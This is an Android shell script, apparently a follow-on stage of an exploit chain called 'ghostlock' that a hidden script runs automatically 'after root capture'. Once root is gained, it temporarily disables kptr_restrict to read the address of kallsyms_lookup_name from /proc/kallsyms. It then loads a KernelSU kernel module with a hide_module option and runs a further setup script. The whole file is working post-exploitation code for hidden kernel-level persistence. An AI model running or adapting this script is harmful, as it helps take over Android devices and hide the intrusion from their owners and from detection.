#!/system/bin/sh
# Automatically run by /data/local/tmp/.ghostlock_root.sh after root capture.
echo "=== ghostlock next step $(date) uid=$(id -u) ==="
OLD_KPTR=$(cat /proc/sys/kernel/kptr_restrict 2>/dev/null)
if [ -w /proc/sys/kernel/kptr_restrict ]; then
  echo 0 > /proc/sys/kernel/kptr_restrict 2>/dev/null
fi
KLN=$(awk '$2 == "kallsyms_lookup_name" && $1 != "0000000000000000" { print "0x" $1; exit }' /proc/kallsyms)
if [ -n "$OLD_KPTR" ] && [ -w /proc/sys/kernel/kptr_restrict ]; then
  echo "$OLD_KPTR" > /proc/sys/kernel/kptr_restrict 2>/dev/null
fi
echo "[*] kptr_restrict=$OLD_KPTR kln=$KLN"
if [ -z "$KLN" ]; then
  echo "[!] kallsyms_lookup_name address not visible even as root"
  exit 1
fi
insmod /data/local/tmp/kernelsu-k419.ko kln="$KLN" hide_module=1
echo "[*] insmod rc=$?"
echo "[*] dmesg tail:"
dmesg 2>/dev/null | grep -i 'ksu419\|kernelsu' | tail -12
sh /data/local/tmp/ksu-setup.sh
echo "[*] ksu-setup rc=$?"
